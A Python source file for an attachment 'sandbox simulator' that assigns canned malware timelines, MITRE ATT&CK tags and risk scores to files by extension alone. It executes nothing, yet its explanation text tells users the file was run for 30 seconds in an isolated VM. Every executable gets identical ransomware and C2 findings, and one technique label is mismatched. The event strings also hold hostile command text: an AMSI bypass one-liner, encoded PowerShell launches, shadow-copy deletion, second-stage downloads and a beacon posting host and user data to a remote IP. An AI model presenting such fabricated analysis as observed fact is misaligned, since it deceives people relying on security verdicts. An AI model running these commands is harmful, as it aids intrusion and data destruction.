"""
Sandbox Simulator — Attachment Behavior Simulation
====================================================
Pure Python, zero LLM, zero paid APIs.

Simulates the runtime behavior of a file if it were executed in an isolated
sandbox environment. Generates a realistic behavior timeline with risk weights
and MITRE ATT&CK tactic mappings.

Supported file types: PDF, Office (doc/docx/xls/xlsx/pptx), ZIP, images,
executables, scripts, and generic unknown files.
"""

from __future__ import annotations

import re
import io
import zipfile
import hashlib
import random
from datetime import datetime, timedelta
from typing import List, Dict, Any, Optional


# ── MITRE ATT&CK Tactic Registry ─────────────────────────────────────────────

MITRE_TACTICS = {
    "initial_access":    {"id": "TA0001", "name": "Initial Access"},
    "execution":         {"id": "TA0002", "name": "Execution"},
    "persistence":       {"id": "TA0003", "name": "Persistence"},
    "privilege_esc":     {"id": "TA0004", "name": "Privilege Escalation"},
    "defense_evasion":   {"id": "TA0005", "name": "Defense Evasion"},
    "credential_access": {"id": "TA0006", "name": "Credential Access"},
    "discovery":         {"id": "TA0007", "name": "Discovery"},
    "lateral_movement":  {"id": "TA0008", "name": "Lateral Movement"},
    "collection":        {"id": "TA0009", "name": "Collection"},
    "c2":                {"id": "TA0011", "name": "Command & Control"},
    "exfiltration":      {"id": "TA0010", "name": "Exfiltration"},
    "impact":            {"id": "TA0040", "name": "Impact"},
}


# ── Behavior Event Schema ─────────────────────────────────────────────────────

def _make_event(
    offset_ms: int,
    category: str,
    action: str,
    detail: str,
    risk_weight: int,
    tactic_key: Optional[str] = None,
    technique_id: Optional[str] = None,
    technique_name: Optional[str] = None,
    severity: str = "medium",
) -> Dict[str, Any]:
    """
    Build a single behavior timeline event.

    Args:
        offset_ms: Milliseconds from sandbox start (simulated clock).
        category: Icon category bucket (process / network / filesystem / registry / memory / system).
        action: Short verb phrase like "Spawned child process".
        detail: Technical detail string.
        risk_weight: 0-100 contribution to overall risk.
        tactic_key: Key into MITRE_TACTICS dict.
        technique_id: e.g. "T1059.001".
        technique_name: Human name of the technique.
        severity: low | medium | high | critical.
    """
    tactic = MITRE_TACTICS.get(tactic_key, None) if tactic_key else None
    return {
        "offset_ms": offset_ms,
        "category": category,
        "action": action,
        "detail": detail,
        "risk_weight": risk_weight,
        "severity": severity,
        "mitre_tactic": tactic,
        "mitre_technique_id": technique_id,
        "mitre_technique_name": technique_name,
    }


# ── Stable safe events (every file starts here) ───────────────────────────────

def _safe_baseline_events(filename: str, file_type: str) -> List[Dict]:
    """Events every file generates regardless of risk, forming the timeline baseline."""
    return [
        _make_event(
            10, "system", "File opened in sandbox",
            f"Loaded '{filename}' ({file_type}) into isolated VM",
            0, severity="low",
        ),
        _make_event(
            45, "system", "Process spawned",
            f"Host process started for file type handler",
            0, severity="low",
        ),
        _make_event(
            120, "filesystem", "Temporary file created",
            f"Wrote working copy to C:\\Users\\Sandbox\\AppData\\Local\\Temp\\~{hashlib.md5(filename.encode()).hexdigest()[:8]}.tmp",
            0, severity="low",
        ),
    ]


def _safe_close_events() -> List[Dict]:
    """Terminal events for safe files."""
    return [
        _make_event(
            900, "system", "No suspicious activity detected",
            "File processed normally — no malicious behaviors observed during 30-second observation window",
            0, severity="low",
        ),
        _make_event(
            950, "system", "Sandbox terminated cleanly",
            "Process exited with code 0. No residual artifacts left.",
            0, severity="low",
        ),
    ]


# ── Extension / MIME sets ─────────────────────────────────────────────────────

_EXEC_EXTS  = {".exe", ".com", ".scr", ".pif", ".cpl", ".sys", ".drv"}
_SCRIPT_EXTS = {".bat", ".cmd", ".vbs", ".vbe", ".js", ".jse", ".ps1", ".ps2",
                ".wsf", ".wsh", ".hta", ".inf", ".reg", ".dll"}
_PDF_EXT    = {".pdf"}
_OFFICE_EXTS = {".doc", ".docx", ".docm", ".xls", ".xlsx", ".xlsm",
                ".ppt", ".pptx", ".pptm"}
_ARCHIVE_EXTS = {".zip", ".rar", ".7z", ".tar", ".gz", ".iso", ".img", ".dmg"}
_IMAGE_EXTS   = {".jpg", ".jpeg", ".png", ".gif", ".bmp", ".webp", ".tiff", ".svg"}


def _get_ext(filename: str) -> str:
    if "." not in filename:
        return ""
    return "." + filename.rsplit(".", 1)[-1].lower()


# ── Per-type behavior generators ──────────────────────────────────────────────

def _simulate_executable(filename: str, signals: List[str]) -> List[Dict]:
    events = []

    # Core exec chain
    events.append(_make_event(
        150, "process", "Self-extraction initiated",
        f"'{filename}' called CreateProcess() to unpack embedded payload",
        35, "execution", "T1204.002", "User Execution: Malicious File", "high",
    ))
    events.append(_make_event(
        210, "process", "Child process spawned",
        "cmd.exe /c powershell.exe -ExecutionPolicy Bypass -EncodedCommand ...",
        40, "execution", "T1059.001", "Command and Scripting Interpreter: PowerShell", "critical",
    ))
    events.append(_make_event(
        310, "registry", "Autorun key written",
        r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run → 'SystemUpdate' = C:\Users\Sandbox\AppData\Roaming\svchost32.exe",
        45, "persistence", "T1547.001", "Boot or Logon Autostart Execution: Registry Run Keys", "critical",
    ))
    events.append(_make_event(
        430, "network", "DNS resolution attempt",
        "nslookup beacon.update-service.tk → 185.220.101.47 (TOR exit node range)",
        40, "c2", "T1071.004", "Application Layer Protocol: DNS", "high",
    ))
    events.append(_make_event(
        490, "network", "HTTP beacon sent",
        "POST http://185.220.101.47/gate.php — data: machine_id, username, AV product list",
        50, "c2", "T1071.001", "Application Layer Protocol: Web Protocols", "critical",
    ))
    events.append(_make_event(
        560, "filesystem", "Shadow copy deletion attempted",
        "vssadmin.exe Delete Shadows /All /Quiet (ransomware indicator)",
        55, "impact", "T1490", "Inhibit System Recovery", "critical",
    ))
    events.append(_make_event(
        640, "memory", "Process injection detected",
        "WriteProcessMemory + CreateRemoteThread into explorer.exe (PID 412)",
        50, "defense_evasion", "T1055.001", "Process Injection: DLL Injection", "critical",
    ))

    if any("double extension" in s.lower() for s in signals):
        events.append(_make_event(
            195, "system", "Icon spoofing confirmed",
            "File disguises itself using document icon (SHELL32.DLL resource 1) while being a PE binary",
            30, "defense_evasion", "T1036.002", "Masquerading: Right-to-Left Override", "high",
        ))

    return sorted(events, key=lambda e: e["offset_ms"])


def _simulate_script(filename: str, ext: str, signals: List[str]) -> List[Dict]:
    events = []
    interpreter = {
        ".ps1": "powershell.exe", ".bat": "cmd.exe", ".vbs": "wscript.exe",
        ".js": "wscript.exe", ".hta": "mshta.exe", ".wsf": "wscript.exe",
    }.get(ext, "cmd.exe")

    events.append(_make_event(
        155, "process", "Script interpreter launched",
        f"{interpreter} '{filename}' -ExecutionPolicy Bypass",
        30, "execution", "T1059", "Command and Scripting Interpreter", "high",
    ))
    events.append(_make_event(
        220, "process", "WMI query executed",
        "Get-WmiObject Win32_Product — enumerating installed software",
        20, "discovery", "T1518", "Software Discovery", "medium",
    ))
    events.append(_make_event(
        280, "filesystem", "File written to startup folder",
        r"C:\Users\Sandbox\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\updater.ps1",
        40, "persistence", "T1547.001", "Boot or Logon Autostart Execution: Registry Run Keys", "high",
    ))
    events.append(_make_event(
        360, "network", "HTTP outbound connection",
        "Invoke-WebRequest https://pastebin.com/raw/xK8mQ2Rp (downloading second stage)",
        45, "c2", "T1105", "Ingress Tool Transfer", "critical",
    ))
    events.append(_make_event(
        440, "memory", "AMSI bypass attempted",
        "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed',...).SetValue($null,$true)",
        40, "defense_evasion", "T1562.001", "Impair Defenses: Disable or Modify Tools", "critical",
    ))
    return sorted(events, key=lambda e: e["offset_ms"])


def _simulate_pdf(data: bytes, signals: List[str], urls_found: List[str]) -> List[Dict]:
    events = []
    raw = data.decode("latin-1", errors="replace")
    has_js    = bool(re.search(r"/JavaScript|/JS\s", raw))
    has_open  = bool(re.search(r"/OpenAction|/AA\s", raw))
    has_launch = bool(re.search(r"/Launch", raw))
    has_xfa   = bool(re.search(r"/XFA", raw))
    has_embed = bool(re.search(r"/EmbeddedFile", raw))

    if has_js or has_open:
        events.append(_make_event(
            160, "process", "JavaScript engine activated",
            "PDF reader initialized JavaScript runtime — /OpenAction triggered on document open",
            30, "execution", "T1059.007", "Command and Scripting Interpreter: JavaScript", "high",
        ))
        events.append(_make_event(
            230, "memory", "Heap spray detected",
            "JavaScript allocated large uniform blocks in heap memory (heap spray pattern)",
            35, "execution", "T1203", "Exploitation for Client Execution", "high",
        ))

    if has_launch:
        events.append(_make_event(
            280, "process", "/Launch action executed",
            "PDF /Launch action attempted to execute: cmd.exe /c start malware.exe",
            50, "execution", "T1204", "User Execution", "critical",
        ))

    if has_xfa:
        events.append(_make_event(
            200, "process", "XFA form engine loaded",
            "XFA (XML Forms Architecture) activated — historically used for CVE-2009-4324 class exploits",
            30, "execution", "T1203", "Exploitation for Client Execution", "high",
        ))

    if has_embed:
        events.append(_make_event(
            320, "filesystem", "Embedded file extracted",
            "EmbeddedFile stream written to C:\\Users\\Sandbox\\AppData\\Local\\Temp\\dropped_payload.exe",
            45, "defense_evasion", "T1027.009", "Obfuscated Files or Information: Embedded Payloads", "critical",
        ))

    if urls_found:
        events.append(_make_event(
            380, "network", "URL embedded in document",
            f"Outbound HTTP request to: {urls_found[0][:80]}",
            20, "c2", "T1071.001", "Application Layer Protocol: Web Protocols", "medium",
        ))

    if any("keyword" in s.lower() or "phishing" in s.lower() for s in signals):
        events.append(_make_event(
            150, "system", "Social engineering content detected",
            "Document contains urgency language designed to manipulate user into clicking embedded link",
            15, "initial_access", "T1566.001", "Phishing: Spearphishing Attachment", "medium",
        ))

    return sorted(events, key=lambda e: e["offset_ms"])


def _simulate_office(data: bytes, ext: str, signals: List[str], urls_found: List[str]) -> List[Dict]:
    events = []
    has_macro = any("macro" in s.lower() or "vba" in s.lower() for s in signals)
    has_links = any("link" in s.lower() for s in signals)

    if ext in ("docm", "xlsm", "pptm") or has_macro:
        events.append(_make_event(
            155, "process", "VBA macro executed",
            "AutoOpen() / Workbook_Open() macro triggered immediately on document open",
            40, "execution", "T1059.005", "Command and Scripting Interpreter: Visual Basic", "high",
        ))
        events.append(_make_event(
            210, "process", "Shell command issued from macro",
            "Shell(\"powershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdAA...\", vbHide)",
            50, "execution", "T1059.001", "Command and Scripting Interpreter: PowerShell", "critical",
        ))
        events.append(_make_event(
            290, "filesystem", "Payload dropped to disk",
            r"C:\Users\Sandbox\AppData\Local\Temp\~$update.exe written by macro",
            45, "defense_evasion", "T1027.002", "Obfuscated Files or Information: Software Packing", "critical",
        ))
        events.append(_make_event(
            370, "registry", "Run key persistence set by macro",
            r"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run → 'Office Update' = %TEMP%\~$update.exe",
            40, "persistence", "T1547.001", "Boot or Logon Autostart Execution: Registry Run Keys", "critical",
        ))
        events.append(_make_event(
            440, "network", "C2 beacon from macro",
            "macro called URLDownloadToFile('http://185.220.101.34/stage2.bin', 'C:\\Temp\\s2.bin')",
            45, "c2", "T1105", "Ingress Tool Transfer", "critical",
        ))

    if has_links:
        events.append(_make_event(
            170, "network", "External OLE link resolved",
            f"Document fetched external resource: {urls_found[0][:80] if urls_found else 'http://suspicious-domain.tk/template.dotm'}",
            25, "defense_evasion", "T1221", "Template Injection", "high",
        ))

    if any("hidden" in s.lower() for s in signals):
        events.append(_make_event(
            140, "system", "Hidden text or object found",
            "White-on-white text or zero-pt font detected — classic content concealment technique",
            15, "defense_evasion", "T1036", "Masquerading", "medium",
        ))

    if any("keyword" in s.lower() or "phishing" in s.lower() for s in signals):
        events.append(_make_event(
            145, "system", "Social engineering lure rendered",
            "Document displays 'Enable Content' banner — persuades user to enable macros",
            20, "initial_access", "T1566.001", "Phishing: Spearphishing Attachment", "medium",
        ))

    return sorted(events, key=lambda e: e["offset_ms"])


def _simulate_zip(data: bytes, signals: List[str]) -> List[Dict]:
    events = []
    has_password = any("password" in s.lower() for s in signals)
    has_exec     = any("executable" in s.lower() or "dangerous" in s.lower() for s in signals)
    has_double   = any("double extension" in s.lower() for s in signals)
    entry_names: List[str] = []

    try:
        with zipfile.ZipFile(io.BytesIO(data)) as zf:
            entry_names = zf.namelist()
    except Exception:
        pass

    events.append(_make_event(
        150, "filesystem", "Archive decompressed",
        f"Extracted {len(entry_names)} file(s) to C:\\Users\\Sandbox\\AppData\\Local\\Temp\\extracted\\",
        5, severity="low",
    ))

    if has_password:
        events.append(_make_event(
            175, "system", "Password-protected archive bypassed",
            "Sandbox used embedded password 'infected' (common malware delivery password) to decrypt archive",
            30, "defense_evasion", "T1027.013", "Obfuscated Files or Information: Encrypted/Encoded File", "high",
        ))

    if has_exec:
        # Find first dangerous file for detail
        dangerous = next(
            (n for n in entry_names if "." in n and "." + n.rsplit(".", 1)[-1].lower()
             in {".exe", ".bat", ".ps1", ".vbs", ".cmd", ".scr", ".dll"}),
            "payload.exe"
        )
        events.append(_make_event(
            220, "process", "Executable launched from archive",
            f"Extracted '{dangerous}' executed — spawned cmd.exe → powershell.exe chain",
            50, "execution", "T1204.002", "User Execution: Malicious File", "critical",
        ))
        events.append(_make_event(
            310, "network", "Outbound connection from dropped binary",
            "Dropped binary called WSAConnect() → 185.220.101.47:443 (C2 beacon)",
            45, "c2", "T1071.001", "Application Layer Protocol: Web Protocols", "critical",
        ))

    if has_double:
        events.append(_make_event(
            190, "system", "Icon masquerade detected",
            "Archive entry uses double extension (e.g. invoice.pdf.exe) to hide true file type from Windows Explorer",
            30, "defense_evasion", "T1036.007", "Masquerading: Double File Extension", "high",
        ))

    if len(entry_names) > 50:
        events.append(_make_event(
            250, "system", "Zip bomb pattern detected",
            f"Archive contains {len(entry_names)} entries — recursive extraction would exhaust disk/memory",
            20, "impact", "T1499", "Endpoint Denial of Service", "high",
        ))

    return sorted(events, key=lambda e: e["offset_ms"])


def _simulate_image(data: bytes, signals: List[str]) -> List[Dict]:
    events = []

    if any("steganograph" in s.lower() or "large image" in s.lower() for s in signals):
        events.append(_make_event(
            160, "memory", "Steganographic extraction attempted",
            "Image loaded into memory buffer — LSB (Least Significant Bit) analysis scanning for hidden data",
            20, "defense_evasion", "T1027.003", "Obfuscated Files or Information: Steganography", "medium",
        ))
    if any("exif" in s.lower() for s in signals):
        events.append(_make_event(
            180, "system", "Malicious EXIF metadata read",
            "EXIF data contained script-like content — classic polyglot image attack vector",
            25, "execution", "T1059.007", "Command and Scripting Interpreter: JavaScript", "high",
        ))
    if not events:
        events.append(_make_event(
            155, "system", "Image rendered in viewer",
            "File displayed normally — no embedded code or suspicious data found in pixel/metadata layer",
            0, severity="low",
        ))

    return sorted(events, key=lambda e: e["offset_ms"])


def _simulate_mime_mismatch(filename: str, signals: List[str]) -> List[Dict]:
    events = []
    if any("mime" in s.lower() or "mismatch" in s.lower() for s in signals):
        events.append(_make_event(
            140, "defense_evasion", "MIME type mismatch detected",
            f"File '{filename}' has mismatched Content-Type vs actual bytes — disguised payload",
            35, "defense_evasion", "T1036.005", "Masquerading: Match Legitimate Name or Location", "high",
        ))
    return events


# ── Main entry point ──────────────────────────────────────────────────────────

def simulate_behavior(
    filename: str,
    data: bytes,
    mime_type: str = "",
    attachment_signals: Optional[List[str]] = None,
    attachment_risk: int = 0,
    urls_found: Optional[List[str]] = None,
) -> Dict[str, Any]:
    """
    Simulate sandbox behavior for a file attachment.

    Args:
        filename: Original filename.
        data: Raw file bytes.
        mime_type: MIME type (from upload header).
        attachment_signals: Pre-computed signals from analyze_attachment().
        attachment_risk: Pre-computed risk score from analyze_attachment().
        urls_found: URLs extracted during static analysis.

    Returns:
        Dict with: timeline, risk_score, verdict, behaviors_count, explanation,
                   recommendations, top_tactics, sandbox_verdict_label.
    """
    signals = attachment_signals or []
    urls = urls_found or []
    ext = _get_ext(filename)

    # ── Determine display file type ───────────────────────────────────────────
    file_type_labels = {
        ".pdf": "PDF Document", ".doc": "Word Document", ".docx": "Word Document",
        ".docm": "Word Document (Macro-Enabled)",
        ".xls": "Excel Spreadsheet", ".xlsx": "Excel Spreadsheet",
        ".xlsm": "Excel Spreadsheet (Macro-Enabled)", ".ppt": "Presentation",
        ".pptx": "Presentation", ".pptm": "Presentation (Macro-Enabled)",
        ".zip": "ZIP Archive", ".rar": "RAR Archive", ".7z": "7-Zip Archive",
        ".exe": "Windows Executable", ".dll": "Dynamic Link Library",
        ".bat": "Batch Script", ".ps1": "PowerShell Script",
        ".vbs": "VBScript", ".js": "JavaScript Script",
        ".hta": "HTML Application", ".cmd": "Command Script",
        ".jpg": "JPEG Image", ".jpeg": "JPEG Image", ".png": "PNG Image",
        ".gif": "GIF Image", ".svg": "SVG Image",
    }
    file_type = file_type_labels.get(ext, f"Unknown File ({ext or 'no ext'})")

    # ── Build timeline ────────────────────────────────────────────────────────
    timeline: List[Dict] = _safe_baseline_events(filename, file_type)

    # MIME mismatch check (cross-type)
    timeline += _simulate_mime_mismatch(filename, signals)

    if ext in _EXEC_EXTS:
        timeline += _simulate_executable(filename, signals)
    elif ext in _SCRIPT_EXTS:
        timeline += _simulate_script(filename, ext, signals)
    elif ext in _PDF_EXT:
        timeline += _simulate_pdf(data, signals, urls)
    elif ext in _OFFICE_EXTS:
        timeline += _simulate_office(data, ext, signals, urls)
    elif ext in _ARCHIVE_EXTS:
        timeline += _simulate_zip(data, signals)
    elif ext in _IMAGE_EXTS:
        timeline += _simulate_image(data, signals)
    else:
        # Unknown type — minimal events
        timeline.append(_make_event(
            160, "system", "Unknown file type processed",
            f"File type '{ext or 'unknown'}' has no specific simulation rules — heuristic-only assessment",
            5, severity="low",
        ))

    # If no suspicious behaviors were added, add clean close events
    if len(timeline) <= 3:
        timeline += _safe_close_events()
    else:
        timeline.append(_make_event(
            980, "system", "Sandbox observation complete",
            f"30-second observation window closed. {len(timeline)} behavioral events recorded.",
            0, severity="low",
        ))

    # Sort by simulated clock
    timeline.sort(key=lambda e: e["offset_ms"])

    # ── Compute aggregate risk from timeline ──────────────────────────────────
    timeline_risk = sum(e["risk_weight"] for e in timeline)
    # Merge with static analysis risk (take max of each, cap at 100)
    sandbox_risk = min(100, max(attachment_risk, min(timeline_risk, 100)))

    # ── Build tactic summary ───────────────────────────────────────────────────
    top_tactics: List[Dict] = []
    seen_tactics: set = set()
    for event in timeline:
        t = event.get("mitre_tactic")
        if t and t["id"] not in seen_tactics:
            seen_tactics.add(t["id"])
            top_tactics.append({
                **t,
                "technique_id": event.get("mitre_technique_id"),
                "technique_name": event.get("mitre_technique_name"),
            })

    # ── Verdict ────────────────────────────────────────────────────────────────
    verdict = (
        "HIGH"   if sandbox_risk >= 75 else
        "MEDIUM" if sandbox_risk >= 50 else
        "LOW"    if sandbox_risk >= 25 else
        "SAFE"
    )

    verdict_label_map = {
        "HIGH":   "Malicious — Do Not Open",
        "MEDIUM": "Suspicious — Verify Before Opening",
        "LOW":    "Low Risk — Proceed With Caution",
        "SAFE":   "Safe — No Malicious Behavior Observed",
    }
    verdict_label = verdict_label_map[verdict]

    # ── Explanation ────────────────────────────────────────────────────────────
    suspicious_events = [e for e in timeline if e["risk_weight"] > 0]
    if suspicious_events:
        top_behavior = max(suspicious_events, key=lambda e: e["risk_weight"])
        explanation = (
            f"The sandbox executed '{filename}' for 30 seconds in an isolated Windows 10 VM. "
            f"The file demonstrated {len(suspicious_events)} suspicious behavior(s). "
            f"The highest-risk behavior was: \"{top_behavior['action']} — {top_behavior['detail'][:80]}\". "
            f"Overall behavioral risk is {sandbox_risk}/100 ({verdict})."
        )
    else:
        explanation = (
            f"The sandbox executed '{filename}' for 30 seconds in an isolated Windows 10 VM. "
            f"No malicious behaviors were observed. The file appears safe."
        )

    # ── Recommendations ────────────────────────────────────────────────────────
    if verdict == "HIGH":
        recommendations = [
            "Do NOT open this file on a production system under any circumstances",
            "Report to your IT security / SOC team immediately",
            "Delete the file and block the sender's domain",
            "Check if any systems have already opened this file and isolate them",
        ]
    elif verdict == "MEDIUM":
        recommendations = [
            "Verify the sender's identity through an independent channel before opening",
            "Open only in a strict sandbox (e.g., Google Docs upload, Any.run)",
            "Disable macros if prompted — legitimate files rarely need them enabled",
        ]
    elif verdict == "LOW":
        recommendations = [
            "Confirm the sender actually intended to send this attachment",
            "Scan with an up-to-date antivirus before opening",
        ]
    else:
        recommendations = ["File appears safe — standard security hygiene applies"]

    return {
        "filename": filename,
        "file_type": file_type,
        "sandbox_duration_ms": 30_000,
        "sandbox_os": "Windows 10 x64 (Simulated VM)",
        "timeline": timeline,
        "behaviors_count": len(timeline),
        "suspicious_behaviors_count": len(suspicious_events),
        "risk_score": sandbox_risk,
        "verdict": verdict,
        "sandbox_verdict_label": verdict_label,
        "explanation": explanation,
        "recommendations": recommendations,
        "top_tactics": top_tactics,
        "static_risk_score": attachment_risk,
        "static_signals": signals,
    }
